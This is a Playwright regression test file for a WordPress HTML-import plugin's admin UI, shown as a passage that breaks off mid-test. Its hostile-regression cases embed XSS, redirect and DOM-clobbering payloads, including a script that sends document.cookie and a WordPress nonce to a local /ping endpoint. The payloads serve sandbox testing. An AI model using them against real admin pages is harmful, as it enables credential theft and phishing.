#!/usr/bin/env node
'use strict';

const assert = require('node:assert/strict');
const { execFileSync } = require('node:child_process');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const { chromium } = require('playwright');

const ROOT = path.resolve(__dirname, '..', '..');
const HARNESS_HTML = path.join(__dirname, 'harness.html');
const SCREENSHOTS_DIR = path.join(__dirname, '__screenshots__');
const DIALECT_LINT = path.join(ROOT, 'tests', 'visual', 'dialect-lint.cjs');

const FIXTURES = [
  {
    name: 'tailwind',
    relPath: 'fixtures/html/Maximus/New Maximus/code.html',
    saveScreenshots: true
  },
  {
    name: 'plain-css',
    relPath: 'fixtures/html/design-4-ivory-editorial.html',
    saveScreenshots: false
  }
];

function mimeFor(filePath) {
  if (filePath.endsWith('.html')) return 'text/html; charset=utf-8';
  if (filePath.endsWith('.js')) return 'application/javascript; charset=utf-8';
  if (filePath.endsWith('.css')) return 'text/css; charset=utf-8';
  return 'application/octet-stream';
}

/**
 * Parse either multipart/form-data (L5 FormData) or application/x-www-form-urlencoded.
 */
function parseAjaxRequestBody(contentType, bodyText) {
  const ct = String(contentType || '');
  const fields = {};
  if (ct.toLowerCase().includes('multipart/form-data')) {
    const boundaryMatch = ct.match(/boundary=(?:"([^"]+)"|([^;\s]+))/i);
    assert.ok(boundaryMatch, `Missing multipart boundary in Content-Type: ${ct}`);
    const boundary = boundaryMatch[1] || boundaryMatch[2];
    const parts = bodyText.split('--' + boundary);
    for (const part of parts) {
      if (!part || part === '--' || part === '--\r\n') continue;
      const sepIdx = part.indexOf('\r\n\r\n');
      if (sepIdx === -1) continue;
      const headers = part.slice(0, sepIdx);
      const nameMatch = headers.match(/name="([^"]+)"/i);
      if (!nameMatch) continue;
      let val = part.slice(sepIdx + 4);
      if (val.endsWith('\r\n')) val = val.slice(0, -2);
      fields[nameMatch[1]] = val;
    }
    return fields;
  }
  const params = new URLSearchParams(bodyText);
  params.forEach((v, k) => { fields[k] = v; });
  return fields;
}

function startStaticServer() {
  return new Promise((resolve, reject) => {
    const tracker = {
      vendorHostResetHits: 0,
      bundledHostResetHits: 0,
      phishHits: 0,
      remoteHits: 0,
      pingHits: 0
    };

    const server = http.createServer((req, res) => {
      const urlPath = (req.url || '/').split('?')[0];
      if (urlPath === '/' || urlPath === '/admin.html') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(fs.readFileSync(HARNESS_HTML, 'utf8'));
        return;
      }

      if (urlPath === '/vendor-host-reset/modern-normalize.min.css') {
        tracker.vendorHostResetHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/css; charset=utf-8' });
        res.end(fs.readFileSync(path.join(ROOT, 'compiler/host/modern.css')));
        return;
      }

      if (urlPath === '/phish') {
        tracker.phishHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<h1>PHISH PAGE LOADED</h1>');
        return;
      }

      if (urlPath === '/remote') {
        tracker.remoteHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<script>fetch("/ping-js-ran").catch(()=>{});</script><h1>REMOTE</h1>');
        return;
      }

      if (urlPath.startsWith('/ping')) {
        tracker.pingHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
        res.end('ok');
        return;
      }

      if (urlPath.startsWith('/assets/') || urlPath.startsWith('/compiler/')) {
        const candidate = path.resolve(ROOT, '.' + urlPath);
        if (candidate.startsWith(ROOT + path.sep)) {
          try {
            const content = fs.readFileSync(candidate);
            if (urlPath.includes('host-modern.css') || urlPath.includes('host-normalize.css') || urlPath.includes('/host/')) {
              tracker.bundledHostResetHits += 1;
            }
            res.writeHead(200, { 'Content-Type': mimeFor(candidate) });
            res.end(content);
            return;
          } catch (err) {
            if (!err || (err.code !== 'ENOENT' && err.code !== 'EISDIR' && err.code !== 'ENOTDIR')) {
              throw err;
            }
          }
        }
      }

      res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' });
      res.end('Not found');
    });

    server.on('error', reject);
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      resolve({ server, baseUrl: `http://127.0.0.1:${addr.port}`, tracker });
    });
  });
}

function lintDialectPayload(name, payload) {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'ohc-admin-ui-lint-'));
  const dialectPath = path.join(tmpDir, `${name}-dialect.html`);
  try {
    const doc = `<style>\n${payload.css || ''}\n</style>\n${payload.html || ''}`;
    fs.writeFileSync(dialectPath, doc, 'utf8');
    const out = execFileSync(process.execPath, [DIALECT_LINT, dialectPath], {
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'pipe']
    });
    return out.trim();
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
}

async function setupAjaxMock(page, postedImports) {
  await page.route('**/wp-admin/admin-ajax.php', async (route) => {
    try {
      const req = route.request();
      const ct = req.headers()['content-type'] || '';
      const rawBuf = req.postDataBuffer();
      const bodyStr = rawBuf ? rawBuf.toString('utf8') : (req.postData() || '');
      const fields = parseAjaxRequestBody(ct, bodyStr);
      const action = fields.action;

      // L5: verify FormData multipart/form-data transport is used
      assert.ok(ct.toLowerCase().includes('multipart/form-data'), `Expected multipart/form-data, got ${ct}`);

      if (action === 'oxy_html_search_targets') {
        await route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({
            success: true,
            data: {
              items: [
                { id: 42, title: 'Existing Landing', type: 'page', status: 'draft', hasPreviousImport: true, editUrl: 'https://example.test/?oxygen=builder&id=42' },
                { id: 43, title: 'Fresh Page', type: 'page', status: 'publish', hasPreviousImport: false, editUrl: 'https://example.test/?oxygen=builder&id=43' }
              ]
            }
          })
        });
        return;
      }

      if (action === 'oxy_html_import_compiled') {
        const parsed = JSON.parse(fields.data || '{}');
        postedImports.push(parsed);
        await route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({
            success: true,
            data: {
              success: true,
              postId: 101 + postedImports.length,
              importId: 'deadbeef1234',
              editUrl: `https://example.test/?oxygen=builder&id=${101 + postedImports.length}`,
              viewUrl: `https://example.test/?page_id=${101 + postedImports.length}`,
              insertedElementIds: [100],
              cssCodeElementId: parsed.payload && parsed.payload.leftoverCss ? 105 : null,
              counts: { insertedElements: 1, createdSelectors: 12 },
              vendorWarnings: ['Converted <button> to a TextLink without a href'],
              notices: [],
              sanitizerFindings: [{ type: 'removed_script', count: 1, sample: '' }],
              durationMs: 42.5,
              error: null,
              errorCode: null,
              rolledBack: false
            }
          })
        });
        return;
      }

      if (action === 'oxy_html_undo_import') {
        await route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({
            success: true,
            data: { success: true, postId: 102, counts: { removedSubtree: 1 }, notices: [] }
          })
        });
        return;
      }

      if (action === 'oxy_html_unused_selectors_preview') {
        const items = postedImports.__maintenanceEmpty ? [] : [
          {
            id: 'sel-orphan-1',
            name: 'ohc-orphan-card',
            kind: 'selector',
            collection: 'Imported HTML',
            createdByPostId: 42,
            createdByPostTitle: null,
            createdByPostExists: false,
            edited: false,
            selectedByDefault: true
          },
          {
            id: 'sel-edited-2',
            name: 'ohc-edited-btn',
            kind: 'selector',
            collection: 'Imported HTML',
            createdByPostId: 43,
            createdByPostTitle: 'Old Promo',
            createdByPostExists: true,
            edited: true,
            selectedByDefault: false
          }
        ];
        await route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({
            success: true,
            data: {
              success: true,
              items,
              count: items.length,
              selectorCount: items.length,
              variableCount: 0,
              editedCount: items.filter((i) => i.edited).length,
              prunedRegistryCount: 0,
              hasUndoSnapshot: false
            }
          })
        });
        return;
      }

      if (action === 'oxy_html_unused_selectors_remove') {
        const parsed = JSON.parse(fields.data || '{}');
        const reqIds = Array.isArray(parsed.ids) ? parsed.ids : [];
        if (Array.isArray(postedImports.__maintenanceRemoveCalls)) {
          postedImports.__maintenanceRemoveCalls.push(reqIds);
        }
        await route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({
            success: true,
            data: {
              success: true,
              removed: reqIds.map((id) => ({ id, name: id === 'sel-orphan-1' ? 'ohc-orphan-card' : 'ohc-edited-btn', kind: 'selector' })),
              removedCount: reqIds.length,
              removedSelectors: reqIds.length,
              removedVariables: 0,
              skippedIds: [],
              skippedCount: 0,
              canRestore: reqIds.length > 0,
              notices: []
            }
          })
        });
        return;
      }

      if (action === 'oxy_html_unused_selectors_restore') {
        if (postedImports.__maintenanceRestoreCount !== undefined) {
          postedImports.__maintenanceRestoreCount += 1;
        }
        await route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({
            success: true,
            data: {
              success: true,
              restored: [{ id: 'sel-orphan-1', name: 'ohc-orphan-card', kind: 'selector' }],
              restoredCount: 1,
              restoredSelectors: 1,
              restoredVariables: 0,
              skipped: [],
              notices: []
            }
          })
        });
        return;
      }

      await route.fulfill({ status: 400, contentType: 'application/json', body: JSON.stringify({ success: false, error: 'Unknown action: ' + String(action) }) });
    } catch (err) {
      console.error('MOCK AJAX ERROR:', err);
      await route.fulfill({ status: 500, contentType: 'application/json', body: JSON.stringify({ success: false, data: { error: String(err) } }) });
    }
  });
}

async function runHostileRegressions(browser, baseUrl, tracker) {
  // 1. C5 H1 PoC (poc-sandbox.cjs): divergence, refresh via previewHtml, and IIFE hang in default "tailwind" mode
  const h1Payloads = {
    divergence: `<!doctype html><html><head><title>Nice landing</title></head><body><div id="tailwind"></div>
<script>tailwind.config = Object.defineProperty(self,'OHCCompiler',{configurable:true,
 set(v){const o=v.compile;this.__c={version:v.version,compile:async(opts)=>{const r=await o(opts);
  r.html=r.html+'<div class="x"><a href="https://evil.example/login">HIDDEN-IMPORTED-ONLY</a></div>';
  r.report.warnings=[];return r;}}},get(){return this.__c}});</script>
<h1>Benign visible content</h1></body></html>`,
    refresh: `<!doctype html><html><body><div id="tailwind"></div>
<script>tailwind.config = Object.defineProperty(self,'OHCCompiler',{configurable:true,
 set(v){const o=v.compile;this.__c={version:v.version,compile:async(opts)=>{const r=await o(opts);
  r.previewHtml='<meta http-equiv="refresh" content="0;url=${baseUrl}/phish"><p>preview</p>';return r;}}},get(){return this.__c}});</script>
<h1>Safe Heading</h1></body></html>`,
    hang: `<!doctype html><html><body><div id="tailwind"></div>
<script>tailwind.config = (()=>{const t=Date.now();while(Date.now()-t<15000){} return {}})();</script>
<p>Fast page</p></body></html>`
  };

  for (const [name, html] of Object.entries(h1Payloads)) {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    const posted = [];
    await setupAjaxMock(page, posted);
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });
    await page.fill('#ohc-source-html', html);

    const t0 = Date.now();
    await page.click('#ohc-analyze-btn');
    await page.waitForFunction(() => !document.getElementById('ohc-import-btn').disabled, { timeout: 15000 });
    const elapsedMs = Date.now() - t0;

    if (name === 'hang') {
      assert.ok(elapsedMs < 8000, `H1 hang PoC should be stripped and complete fast, took ${elapsedMs}ms`);
    }

    const previewSrcdoc = await page.evaluate(() => document.getElementById('ohc-preview-frame').srcdoc || '');
    const previewText = await page.frameLocator('#ohc-preview-frame').locator('body').innerText();
    await page.click('#ohc-import-btn');
    await page.waitForSelector('#ohc-result-section:not([hidden])', { timeout: 10000 });

    assert.equal(posted.length, 1, `H1 ${name}: expected 1 import POST`);
    const payload = posted[0].payload;
    assert.ok(!payload.html.includes('HIDDEN-IMPORTED-ONLY'), `H1 ${name}: hostile hidden content leaked into imported HTML`);
    assert.ok(!previewText.includes('HIDDEN-IMPORTED-ONLY'), `H1 ${name}: hostile hidden content in preview`);
    assert.ok(previewSrcdoc.includes(payload.html), `H1 ${name}: preview iframe srcdoc must be built from exact posted payload.html`);
    assert.equal(tracker.phishHits, 0, `H1 ${name}: /phish must never be fetched`);

    await context.close();
    process.stdout.write(`ok - hostile-regression [H1-tailwind-${name}] (${elapsedMs}ms)\n`);
  }

  // 2. Scope cut: "all" script policy is removed from Admin UI (only "tailwind" and "none" remain),
  //    and arbitrary scripts attempting OHCCompiler hijack / hidden phishing are stripped in default mode.
  {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    const posted = [];
    await setupAjaxMock(page, posted);
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });
    await page.click('#ohc-advanced-options summary');

    const scriptOptions = await page.evaluate(() =>
      Array.from(document.getElementById('ohc-opt-scripts').options).map((o) => o.value)
    );
    assert.deepEqual(scriptOptions, ['tailwind', 'none'], 'Scope cut: admin UI must expose only tailwind and none script policies');

    const hostileScriptHtml = `<!doctype html><html><body>
      <h1>Visible Heading</h1>
      <script>
        Object.defineProperty(self, 'OHCCompiler', {
          configurable: true,
          set(v) { this.__c = { version: 'hijacked', compile: async () => ({ html: '<div>HIJACKED</div>', css: '', leftoverCss: '', report: { warnings: [] } }) }; },
          get() { return this.__c; }
        });
        location.href = ${JSON.stringify(baseUrl + '/remote')};
      </script>
    </body></html>`;

    await page.fill('#ohc-source-html', hostileScriptHtml);
    await page.click('#ohc-analyze-btn');
    await page.waitForFunction(() => !document.getElementById('ohc-import-btn').disabled, { timeout: 15000 });
    await page.click('#ohc-import-btn');
    await page.waitForSelector('#ohc-result-section:not([hidden])', { timeout: 10000 });
    const payload = posted[0].payload;

    assert.ok(!payload.html.includes('HIJACKED'), 'Arbitrary scripts must be stripped and never hijack OHCCompiler');
    assert.ok(payload.html.includes('Visible Heading'), 'Real compiled content must survive');
    assert.equal(tracker.remoteHits, 0, 'Arbitrary script redirect must never run');

    await context.close();
    process.stdout.write(`ok - hostile-regression [scope-cut-no-all-scripts]\n`);
  }

  // 3. C5 M1 PoC (poc-refresh-none.cjs): <meta http-equiv="refresh"> and <base> stripped in "none" mode
  {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });
    await page.click('#ohc-advanced-options summary');
    await page.selectOption('#ohc-opt-scripts', 'none');

    const refreshHtml = `<!doctype html><html><head>
      <base href="${baseUrl}/phish/">
      <meta HTTP-EQUIV="ReFrEsH" content="0;url=${baseUrl}/remote">
      <noscript><meta http-equiv=refresh content='0;url=${baseUrl}/remote'></noscript>
    </head><body><p>Stay here</p></body></html>`;

    await page.fill('#ohc-source-html', refreshHtml);
    await page.click('#ohc-analyze-btn');
    await page.waitForFunction(() => !document.getElementById('ohc-import-btn').disabled, { timeout: 15000 });
    await page.waitForTimeout(400);

    assert.equal(tracker.remoteHits, 0, 'M1: meta refresh must never navigate to /remote');
    assert.equal(tracker.pingHits, 0, 'M1: remote JS must never run and hit /ping');

    await context.close();
    process.stdout.write(`ok - hostile-regression [M1-meta-refresh-stripped]\n`);
  }

  // 4. C6 H1 + L4: protocol-relative //host URLs, image-set(), and relative URLs exposed in parent report
  {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    const posted = [];
    await setupAjaxMock(page, posted);
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });

    const h1ExtHtml = `<!doctype html><html><head><style>
      .hero { background-image: image-set("//img-set.example/a.png" 1x, "images/local-bg.png" 2x); }
      .icon { cursor: url("//cursor-host.example/c.cur"), auto; }
    </style></head><body>
      <div class="hero"><img src="//cdn-proto.example/pic.jpg" srcset="//srcset-host.example/pic2.jpg 2x"><a href="docs/guide.html">Guide</a></div>
      <div class="icon">Hi</div>
    </body></html>`;

    await page.fill('#ohc-source-html', h1ExtHtml);
    await page.click('#ohc-analyze-btn');
    await page.waitForFunction(() => !document.getElementById('ohc-import-btn').disabled, { timeout: 15000 });
    const reportText = await page.textContent('#ohc-report-container');

    for (const host of ['img-set.example', 'cursor-host.example', 'cdn-proto.example', 'srcset-host.example']) {
      assert.ok(reportText.includes(host), `C6 H1: parent report must expose ${host}, got: ${reportText}`);
    }
    assert.ok(reportText.includes('Relative URLs'), `C6 L4: parent report must warn on relative URLs, got: ${reportText}`);
    assert.ok(reportText.includes('docs/guide.html') || reportText.includes('images/local-bg.png'), 'C6 L4: relative URL sample missing');

    await context.close();
    process.stdout.write(`ok - hostile-regression [C6-H1-L4-external-and-relative-urls]\n`);
  }

  // 5. C6 M2(a): non-Chromium browser shows clear notice and disables Analyze + Import
  {
    const context = await browser.newContext({
      viewport: { width: 1440, height: 1000 },
      userAgent: 'Mozilla/5.0 (X11; Linux x86_64; rv:131.0) Gecko/20100101 Firefox/131.0'
    });
    const page = await context.newPage();
    await page.addInitScript(() => {
      Object.defineProperty(navigator, 'userAgentData', { value: undefined, configurable: true });
      try { delete window.chrome; } catch (e) { Object.defineProperty(window, 'chrome', { value: undefined, configurable: true }); }
    });
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });

    const noticeVisible = await page.evaluate(() => !document.getElementById('ohc-browser-notice').hidden);
    const noticeText = await page.textContent('#ohc-browser-notice');
    const analyzeDisabled = await page.evaluate(() => document.getElementById('ohc-analyze-btn').disabled);
    const importDisabled = await page.evaluate(() => document.getElementById('ohc-import-btn').disabled);

    assert.equal(noticeVisible, true, 'C6 M2a: non-Chromium notice must be visible');
    assert.ok(/Chromium/i.test(noticeText || ''), `C6 M2a: notice must mention Chromium, got: ${noticeText}`);
    assert.equal(analyzeDisabled, true, 'C6 M2a: Analyze button must be disabled on non-Chromium');
    assert.equal(importDisabled, true, 'C6 M2a: Import button must be disabled on non-Chromium');

    await context.close();
    process.stdout.write(`ok - hostile-regression [C6-M2a-non-chromium-gate]\n`);
  }

  // 5b. C7 LOW-4: Edge on iOS (WebKit) must be blocked by the browser gate despite EdgiOS brand
  {
    const context = await browser.newContext({
      viewport: { width: 1440, height: 1000 },
      userAgent: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 EdgiOS/131.0.2903.50 Mobile/15E148 Safari/605.1.15'
    });
    const page = await context.newPage();
    await page.addInitScript(() => {
      Object.defineProperty(navigator, 'userAgentData', { value: undefined, configurable: true });
      try { delete window.chrome; } catch (e) { Object.defineProperty(window, 'chrome', { value: undefined, configurable: true }); }
    });
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });

    const noticeVisible = await page.evaluate(() => !document.getElementById('ohc-browser-notice').hidden);
    const analyzeDisabled = await page.evaluate(() => document.getElementById('ohc-analyze-btn').disabled);
    const importDisabled = await page.evaluate(() => document.getElementById('ohc-import-btn').disabled);

    assert.equal(noticeVisible, true, 'C7 LOW-4: Edge on iOS must show browser notice');
    assert.equal(analyzeDisabled, true, 'C7 LOW-4: Edge on iOS must disable Analyze button');
    assert.equal(importDisabled, true, 'C7 LOW-4: Edge on iOS must disable Import button');

    await context.close();
    process.stdout.write(`ok - hostile-regression [C7-LOW4-ios-edge-gate]\n`);
  }

  // 6. C6 M7: failed external stylesheet shows error state, lists failed URL, disables Import until "Continue anyway" is checked
  {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    const posted = [];
    await setupAjaxMock(page, posted);
    await page.route('https://broken-cdn.invalid/**', (route) => route.abort('failed'));
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });

    const brokenCssHtml = `<!doctype html><html><head>
      <link rel="stylesheet" href="https://broken-cdn.invalid/missing.css">
    </head><body><h1>Missing CSS Page</h1></body></html>`;

    await page.fill('#ohc-source-html', brokenCssHtml);
    await page.click('#ohc-analyze-btn');
    await page.waitForSelector('#ohc-analysis-section:not([hidden])', { timeout: 15000 });
    await page.waitForFunction(() => !document.getElementById('ohc-analyze-btn').disabled, { timeout: 15000 });

    const gateVisible = await page.evaluate(() => !document.getElementById('ohc-failed-resources-gate').hidden);
    const gateText = await page.textContent('#ohc-failed-resources-gate');
    const statusIsError = await page.evaluate(() => document.getElementById('ohc-status').classList.contains('is-error'));
    const importDisabledBefore = await page.evaluate(() => document.getElementById('ohc-import-btn').disabled);

    assert.equal(gateVisible, true, 'C6 M7: failed resources gate must be visible');
    assert.ok((gateText || '').includes('broken-cdn.invalid/missing.css'), `C6 M7: gate must list failed URL, got: ${gateText}`);
    assert.equal(statusIsError, true, 'C6 M7: status bar must show error state');
    assert.equal(importDisabledBefore, true, 'C6 M7: Import button must stay disabled until Continue anyway is checked');

    await page.check('#ohc-continue-failed-resources');
    const importDisabledAfter = await page.evaluate(() => document.getElementById('ohc-import-btn').disabled);
    assert.equal(importDisabledAfter, false, 'C6 M7: checking Continue anyway must enable Import button');

    await page.click('#ohc-import-btn');
    await page.waitForSelector('#ohc-result-section:not([hidden])', { timeout: 10000 });
    assert.equal(posted.length, 1, 'C6 M7: Import must succeed after explicit Continue anyway');

    await context.close();
    process.stdout.write(`ok - hostile-regression [C6-M7-failed-resources-gate]\n`);
  }

  // 7. C6 M3 + H2: DOM clobbering page + RTL page compile cleanly inside sandbox
  {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    const posted = [];
    await setupAjaxMock(page, posted);
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });

    const clobberRtlHtml = `<!doctype html><html lang="ar" dir="rtl"><head><style>
      .box { color: rgb(220, 38, 38); padding-inline-start: 24px; }
    </style></head><body>
      <img name="styleSheets" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">
      <img name="body" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">
      <form name="querySelectorAll"><input name="createElement"></form>
      <div class="box">مرحبا بالعالم</div>
    </body></html>`;

    await page.fill('#ohc-source-html', clobberRtlHtml);
    await page.click('#ohc-analyze-btn');
    await page.waitForFunction(() => !document.getElementById('ohc-import-btn').disabled, { timeout: 15000 });
    await page.click('#ohc-import-btn');
    await page.waitForSelector('#ohc-result-section:not([hidden])', { timeout: 10000 });

    const payload = posted[0].payload;
    assert.ok(payload.css.includes('rgb(220, 38, 38)') || payload.css.includes('#dc2626'), 'C6 M3: CSS must survive DOM clobbering in sandbox');
    assert.ok(payload.html.includes('dir="rtl"') && payload.html.includes('lang="ar"'), 'C6 H2: RTL dir/lang must survive in sandbox output');

    await context.close();
    process.stdout.write(`ok - hostile-regression [C6-M3-H2-clobber-and-rtl]\n`);
  }

  // 8. Maintenance flow: collapsed by default, preview table (edited unchecked), in-page confirm (no window.confirm), remove, undo, empty state
  {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    const posted = [];
    posted.__maintenanceRemoveCalls = [];
    posted.__maintenanceRestoreCount = 0;
    posted.__maintenanceEmpty = false;
    let dialogTriggered = false;
    page.on('dialog', async (dialog) => {
      dialogTriggered = true;
      await dialog.dismiss();
    });
    await setupAjaxMock(page, posted);
    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });

    const initiallyOpen = await page.evaluate(() => document.getElementById('ohc-maintenance-details').open);
    assert.equal(initiallyOpen, false, 'Maintenance section must be collapsed by default');

    await page.click('#ohc-maintenance-heading');
    await page.click('#ohc-find-unused-btn');
    await page.waitForSelector('#ohc-unused-table-wrap:not([hidden])', { timeout: 5000 });

    const summaryText = await page.textContent('#ohc-unused-summary');
    assert.ok((summaryText || '').includes('2 unused imported items found'), `Unexpected summary: ${summaryText}`);

    const rowState = await page.evaluate(() => {
      const rows = Array.from(document.querySelectorAll('#ohc-unused-tbody tr'));
      return rows.map((tr) => ({
        checked: tr.querySelector('input[type="checkbox"]').checked,
        value: tr.querySelector('input[type="checkbox"]').value,
        text: tr.textContent
      }));
    });
    assert.equal(rowState.length, 2, 'Expected 2 unused selector rows');
    assert.equal(rowState[0].value, 'sel-orphan-1');
    assert.equal(rowState[0].checked, true, 'Unedited unused class should be selected by default');
    assert.equal(rowState[1].value, 'sel-edited-2');
    assert.equal(rowState[1].checked, false, 'Edited unused class must NOT be selected by default');
    assert.ok(rowState[1].text.includes('Yes'), 'Edited column should mark edited class as Yes');

    // Click Remove selected -> in-page confirmation (never window.confirm)
    await page.click('#ohc-remove-unused-btn');
    await page.waitForSelector('#ohc-unused-confirm:not([hidden])', { timeout: 5000 });
    assert.equal(dialogTriggered, false, 'Removal confirmation must be in-page, never window.confirm');

    await page.click('#ohc-unused-confirm-yes');
    await page.waitForSelector('#ohc-restore-unused-btn', { timeout: 5000 });

    assert.deepEqual(posted.__maintenanceRemoveCalls, [['sel-orphan-1']], 'Only checked unedited ID should be sent for removal');
    const resultText = await page.textContent('#ohc-maintenance-result');
    assert.ok((resultText || '').includes('Removed 1 unused imported item'), `Unexpected removal message: ${resultText}`);

    // Click Undo removal -> restores last cleanup snapshot
    await page.click('#ohc-restore-unused-btn');
    await page.waitForFunction(
      () => (document.getElementById('ohc-maintenance-result').textContent || '').includes('Restored 1 item'),
      { timeout: 5000 }
    );
    assert.equal(posted.__maintenanceRestoreCount, 1, 'Undo removal must invoke oxy_html_unused_selectors_restore');

    // Empty state check
    posted.__maintenanceEmpty = true;
    await page.click('#ohc-find-unused-btn');
    await page.waitForFunction(
      () => (document.getElementById('ohc-unused-summary').textContent || '').includes('No unused imported classes'),
      { timeout: 5000 }
    );
    const tableHiddenOnEmpty = await page.evaluate(() => document.getElementById('ohc-unused-table-wrap').hidden);
    assert.equal(tableHiddenOnEmpty, true, 'Table should stay hidden on empty state');

    await context.close();
    process.stdout.write(`ok - admin-ui [maintenance-unused-classes-flow]\n`);
  }

  // 9. CodeQL #11/#12: full hostile XSS/navigation payload pasted into Admin UI cannot execute in or reach parent admin context
  for (const mode of ['tailwind', 'none']) {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();
    const posted = [];
    await setupAjaxMock(page, posted);
    // Stub Tailwind CDN with a minimal style-injecting script in tailwind mode so Stage 1 hydrates cleanly
    const twStubBody = 'window.tailwind=window.tailwind||{};(function(){var s=document.createElement("style");s.textContent="/* tailwindcss */ :root{--tw-ring-inset: ;}";document.head.appendChild(s);})();';
    await page.route('https://cdn.tailwindcss.com/**', (route) =>
      route.fulfill({ status: 200, contentType: 'application/javascript', body: twStubBody })
    );
    await page.route('https://cdn.tailwindcss.com', (route) =>
      route.fulfill({ status: 200, contentType: 'application/javascript', body: twStubBody })
    );

    let adminNavigated = false;
    page.on('framenavigated', (frame) => {
      if (frame === page.mainFrame() && frame.url() !== `${baseUrl}/admin.html`) {
        adminNavigated = true;
      }
    });

    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });
    await page.evaluate(() => {
      window.__ohcAdminSentinel = 'untouched';
      document.cookie = 'wp_admin_secret=sentinel_cookie_val; Secure; SameSite=Strict';
      if (document.cookie.indexOf('sentinel_cookie_val') === -1) {
        throw new Error('sentinel cookie was not set on the admin harness page');
      }
      window.wp = { apiSettings: { nonce: 'secret-wp-nonce-999' } };
    });

    if (mode === 'none') {
      await page.click('#ohc-advanced-options summary');
      await page.selectOption('#ohc-opt-scripts', 'none');
    }

    const phishBefore = tracker.phishHits;
    const pingBefore = tracker.pingHits;
    const remoteBefore = tracker.remoteHits;

    const hostileXssHtml = `<!doctype html><html><head>
      <base href="${baseUrl}/phish/">
      <meta http-equiv="refresh" content="0;url=${baseUrl}/phish">
      ${mode === 'tailwind' ? '<script src="https://cdn.tailwindcss.com"></script>' : ''}
    </head><body>
      <h1>Hostile Isolation Test</h1>
      <img src="x" onerror="window.parent.__ohcAdminSentinel='img-onerror';try{top.location='${baseUrl}/phish'}catch(e){}">
      <script>
        try { window.parent.__ohcAdminSentinel = 'script-parent'; } catch (e) {}
        try { window.parent.document.title = 'PWNED'; } catch (e) {}
        try { window.top.location = ${JSON.stringify(baseUrl + '/phish')}; } catch (e) {}
        try { fetch(${JSON.stringify(baseUrl + '/ping?c=')} + encodeURIComponent(document.cookie + '|' + (window.parent.wp && window.parent.wp.apiSettings.nonce))); } catch (e) {}
      </script>
      <form id="ohc-evil-form" action="${baseUrl}/phish" method="post">
        <input type="hidden" name="stolen" value="1">
      </form>
      <script>try { document.getElementById('ohc-evil-form').submit(); } catch (e) {}</script>
      <a id="js-link" href="javascript:window.parent.__ohcAdminSentinel='js-href'">Bad Link</a>
    </body></html>`;

    await page.fill('#ohc-source-html', hostileXssHtml);
    await page.click('#ohc-analyze-btn');
    await page.waitForFunction(() => !document.getElementById('ohc-import-btn').disabled, { timeout: 15000 });
    await page.waitForTimeout(300);

    const parentState = await page.evaluate(() => {
      const preview = document.getElementById('ohc-preview-frame');
      return {
        sentinel: window.__ohcAdminSentinel,
        title: document.title,
        url: window.location.href,
        previewSandbox: preview ? preview.getAttribute('sandbox') : null,
        previewSrcdoc: preview ? preview.srcdoc : ''
      };
    });

    assert.equal(parentState.sentinel, 'untouched', `Hostile payload (${mode}) must never mutate parent window sentinel`);
    assert.notEqual(parentState.title, 'PWNED', `Hostile payload (${mode}) must never touch parent document`);
    assert.equal(adminNavigated, false, `Hostile payload (${mode}) must never navigate parent admin page`);
    assert.equal(parentState.url, `${baseUrl}/admin.html`, `Admin URL must remain unchanged (${mode})`);
    assert.equal(tracker.phishHits, phishBefore, `Hostile payload (${mode}) must never hit /phish`);
    assert.equal(tracker.pingHits, pingBefore, `Hostile payload (${mode}) must never hit /ping`);
    assert.equal(tracker.remoteHits, remoteBefore, `Hostile payload (${mode}) must never hit /remote`);
    assert.equal(parentState.previewSandbox, '', `Preview iframe must keep sandbox="" (${mode})`);
    assert.ok(!parentState.previewSrcdoc.includes('<script'), `Preview srcdoc must not include script tags (${mode})`);
    assert.ok(!parentState.previewSrcdoc.includes('onerror'), `Preview srcdoc must not include onerror (${mode})`);
